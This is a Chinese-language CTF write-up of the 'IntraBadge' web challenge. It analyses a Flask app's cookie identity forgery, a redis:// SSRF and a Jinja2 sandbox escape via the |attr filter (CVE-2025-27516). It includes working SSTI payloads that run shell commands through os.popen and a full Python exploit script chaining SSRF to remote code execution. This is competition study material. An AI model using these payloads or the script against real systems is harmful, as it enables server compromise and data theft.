---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: IntraBadge
方向: Web（Cookie 身份伪造 · redis:// SSRF · Jinja2 沙箱逃逸）
来源:
  - 先知社区 frank1q22《长城杯半决赛三道 Web——从 redis SSRF、ZipSlip 到 glibc iconv 溢出》2026-03-23
  - https://xz.aliyun.com/news/91812
  - https://blog.chaomixian.top/posts/2026-ciscn-ccb-semi
  - 附件一手源码：https://github.com/CTF-Archives/2025-CCB-CISCN-Semis → IntraBadge.zip
抓取时间: 2026-12-13
完整度: 完整（附件源码逐行核对 + 官方题面 + 两篇公开题解交叉验证；flag 字面值未公开，不臆造）
---

# IntraBadge

- 方向：Web（AWDP 攻击题）
- 附件：`IntraBadge.zip`（`app.py` 5849 B / `utils.py` 1383 B / `templates\{base,dashboard,preview,template}.html`），纯源码，无二进制
- 官方题面（攻击/防御描述同文）：

> 某企业开发了一套用于内部员工展示的"徽章卡片系统"，员工可自定义展示模板并填写头像 URL，由系统自动抓取并缓存头像资源后进行页面渲染。在开发阶段，为了便于调试与快速上线，部分模板渲染与资源抓取功能未进行严格安全限制。

- 公开题解标注的攻击链：**SSRF 读 Redis → Jinja2 沙箱逃逸 → RCE**

## 一、业务与源码结构（附件逐行核对）

`app.py` 是一条极简 Flask 单文件应用，全部状态都在 Redis 里，没有 session、没有用户表、没有密码校验：

| 路由 | 方法 | 作用 |
|---|---|---|
| `/prefs?u=` | GET | 把任意 `u` 写进 `Cookie: user`（`safe_key` 规范化后） |
| `/`、`/dashboard` | GET | 展示徽章卡片（读 `tpl:<user>`、`avatar_url:<user>`、`avatarbin:<user>`） |
| `/template` | GET/POST | 编辑自定义 Jinja2 模板，`rdb.set(f"tpl:{user}", tpl[:5000])` |
| `/avatar` | POST | 保存头像 URL，`rdb.set(f"avatar_url:{user}", url[:2000])` |
| `/avatar/refresh` | POST | 取回 URL → `fetch_resource(url)` → 结果写 `avatarbin:<user>` |
| `/avatar/file` | GET | 原样吐出 `avatarbin`（要求 Content-Type 以 `image/` 开头） |
| `/preview` | GET | **`SandboxedEnvironment` 渲染用户模板**，结果在 `preview.html` 里 `{{ rendered|safe }}` |
| `/debug/diag` | GET | 回显 `avatarmeta:<user>`，并硬编码吐 `"redis": "127.0.0.1:6379"` |

关键一手代码（`app.py:26-27`、`utils.py:16-21`）：

```python
def _get_user():
    return safe_key(request.cookies.get("user", "guest"))

def safe_key(s: str) -> str:
    s = (s or "").strip()
    if not s:
        return "guest"
    s = re.sub(r"[^a-zA-Z0-9_\-]", "_", s)[:32]
    return s or "guest"
```

`safe_key` 只做「非字母数字下划线连字符 → `_` + 截断 32」的**规范化**，不是鉴权。`Cookie: user=admin` 即 admin，无任何凭据校验。

## 二、第一个漏洞：`fetch_resource` 支持 `redis://`

`utils.py:24-46` 全文如下（附件原文）：

```python
def fetch_resource(url: str, timeout: float = 2.0):
    u = urlparse((url or "").strip())
    scheme = (u.scheme or "").lower()

    if scheme in ("http", "https"):
        resp = requests.get(url, timeout=timeout, allow_redirects=True)
        ctype = resp.headers.get("Content-Type", "application/octet-stream")
        data = (resp.content or b"")[:200000]
        return data, ctype, {"scheme": scheme, "status": resp.status_code}

    if scheme == "redis":
        host = u.hostname or "127.0.0.1"
        port = u.port or 6379
        path = (u.path or "/").lstrip("/")
        parts = path.split("/", 1)
        db = int(parts[0]) if parts and parts[0].isdigit() else 0
        key = parts[1] if len(parts) > 1 else ""

        r = redis.Redis(host=host, port=port, db=db, socket_timeout=1)
        val = r.get(key) or b""
        return val[:200000], "application/octet-stream", {"scheme": "redis", "db": db, "key": key}

    raise ValueError("unsupported scheme")
```

`redis://host:port/db/key` 会被 `redis-py` 客户端直接连上去执行 `GET key`。配合 `avatar_set`（`app.py:112-117`）**不校验 scheme**：

```python
@app.post("/avatar")
def avatar_set():
    user = _get_user()
    url = (request.form.get("avatar_url", "") or "").strip()
    rdb.set(f"avatar_url:{user}", url[:2000])
    return redirect(url_for("dashboard"))
```

于是 `POST /avatar` 存 `redis://127.0.0.1:6379/0/<key>` → `POST /avatar/refresh` 触发 `fetch_resource` → 本地 Redis 的 `<key>` 值被写入 `avatarbin:<user>` → 在模板里 `{{ avatar_raw_text() }}` 就把它打印出来。

> 注：`ALLOWED_URL_SCHEMES = {'http','https'}` 这类常量在附件里并不存在；题解里提到它，属作者对"本应如此"的描述。附件里**确实没有任何 scheme 白名单**。

## 三、第二个漏洞：Jinja2 `SandboxedEnvironment` 被 `|attr` 绕过

`app.py:16-23`：

```python
_user_tpl_env = SandboxedEnvironment(
    autoescape=True,
)

def render_user_template(tpl: str, **context) -> str:
    template = _user_tpl_env.from_string(tpl or "")
    return template.render(**context)
```

`/preview` 的上下文（`app.py:174-185`）里塞了两个**闭包函数** `avatar_raw_text` / `avatar_raw_b64`——这是逃逸的关键燃料：函数对象带 `__globals__`，等于整个 `app.py` 的模块命名空间。

`SandboxedEnvironment` 的三层防线都作用在 `environment.getattr()` 上：
1. `is_internal_attribute(obj, attr)` — 拦 `__class__` / `__globals__` / `__subclasses__` 等双下划线属性；
2. `is_safe_attribute(obj, attr, value)` — 额外拦 `str.format` / `str.format_map`（格式化字符串可遍历属性，是已知逃逸向量）；
3. `unsafe_undefined` — 拦截时不抛异常，返回 `Undefined` 静默失败。

但模板有两条属性访问路径：点号 `obj.attr` 走 `environment.getattr()`（三层全生效），`|attr("x")` 走 `jinja2/filters.py:do_attr`。**CVE-2025-27516（Jinja2 < 3.1.6）** 的漏洞版 `do_attr` 先用**原生** `getattr()` 取值，再调 `is_safe_attribute` 检查：

```python
def do_attr(environment, obj, name):
    try:
        name = str(name)
    except UnicodeError:
        pass
    else:
        try:
            value = getattr(obj, name)          # ← 原生 getattr
        except AttributeError:
            pass
        else:
            if environment.sandboxed:
                environment = t.cast("SandboxedEnvironment", environment)
                if not environment.is_safe_attribute(obj, name, value):
                    return environment.unsafe_undefined(obj, name)
            return value
    return environment.undefined(obj=obj, name=name)
```

原生 `getattr` 拿到的 `str.format` 是**未经沙箱包装**的原始方法，调用它时不再受约束。修复（commit `90457bbf33b8662926ae65cdde4c4c32e756e403`）改成先用 `inspect.getattr_static()` 验存在性，再走 `environment.getattr()` 取值。

两条利用 payload（与作者的补丁测试用例同构）：

```jinja2
{# 直接过 |attr 拿 __globals__ #}
{{ avatar_raw_text|attr("__globals__")|attr("__getitem__")("os")|attr("popen")("cat /flag")|attr("read")() }}

{# 借 str.format 的属性遍历 #}
{{ "{0.__globals__[os].popen(cat /flag).read()}" | attr("format")(avatar_raw_text) }}
```

前置条件：目标 Jinja2 < 3.1.6。附件 `Dockerfile`/依赖未锁版本 → 取决于构建时 PyPI 最新版；≥ 3.1.6 时这条路堵死，只能停在 SSRF 读 Redis。

## 四、第三个漏洞：`autoescape=True` + `|safe` 等于没设

`preview.html:9` 是服务端模板（不是用户模板）：

```html
{{ rendered|safe }}
```

`SandboxedEnvironment(autoescape=True)` 保护的是**用户模板内部**的输出转义；用户模板的渲染结果被 `|safe` 原样插进外层页面，等于把用户可控 HTML 直接落进响应。所以哪怕不做沙箱逃逸，也能拿 XSS（对 AWDP 场景价值有限，但审计时必须记一笔）。

## 五、完整利用脚本

```python
#!/usr/bin/env python3
"""
IntraBadge AWDP 攻击脚本
  阶段一：SSRF 读 Redis（redis:// scheme）拿 flag（若 flag 存在 Redis 里）
  阶段二：Jinja2 |attr 沙箱逃逸 RCE（需 Jinja2 < 3.1.6）
用法：python exp.py http://TARGET:5000
"""
import re
import sys

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"
USER = "admin"          # safe_key 只做规范化，Cookie 直接给 admin 即是 admin


def session() -> requests.Session:
    s = requests.Session()
    s.cookies.set("user", USER)
    return s


def set_template(s, tpl: str):
    return s.post(f"{TARGET}/template", data={"tpl": tpl}, timeout=5)


def set_avatar_url(s, url: str):
    return s.post(f"{TARGET}/avatar", data={"avatar_url": url}, timeout=5)


def refresh_avatar(s):
    return s.post(f"{TARGET}/avatar/refresh", timeout=8)


def preview(s) -> str:
    return s.get(f"{TARGET}/preview", timeout=8).text


def stage1_redis_ssrf(s, key: str = "flag") -> str:
    """redis:// SSRF：读取本地 Redis 的指定 key 并回显。"""
    set_avatar_url(s, f"redis://127.0.0.1:6379/0/{key}")
    refresh_avatar(s)
    set_template(s, "{{ avatar_raw_text() }}")
    return preview(s)


def stage2_ssti_rce(s, cmd: str = "cat /flag") -> str:
    """Jinja2 |attr 沙箱逃逸（CVE-2025-27516，要求 Jinja2 < 3.1.6）。"""
    payload = (
        '{{ avatar_raw_text|attr("__globals__")'
        '|attr("__getitem__")("os")'
        f'|attr("popen")("{cmd}")'
        '|attr("read")() }}'
    )
    set_template(s, payload)
    return preview(s)


def main():
    s = session()

    # 先试 Redis（大部分 AWDP 环境把 flag 放在这里）
    html = stage1_redis_ssrf(s, "flag")
    m = re.search(r"flag\{[^}]*\}", html)
    if m:
        print("[+] flag via redis:// SSRF:", m.group(0))
        return

    # 环境不是 image/* 时 /avatar/file 会 415，但 /preview 的闭包不检查 ctype，
    # 所以上面的回显路径依然成立；若仍为空，说明 key 不在 Redis 里。
    # 转沙箱逃逸
    html = stage2_ssti_rce(s, "cat /flag")
    m = re.search(r"flag\{[^}]*\}", html)
    if m:
        print("[+] flag via Jinja2 escape:", m.group(0))
        return

    print("[-] 未命中。可能原因：Jinja2 >= 3.1.6（沙箱已修）、flag 不在 /flag、"
          "或需要先 /avatar/refresh 让 ctype 变成 image/* 才能走 /avatar/file 回显")
    print(html[:2000])


if __name__ == "__main__":
    main()
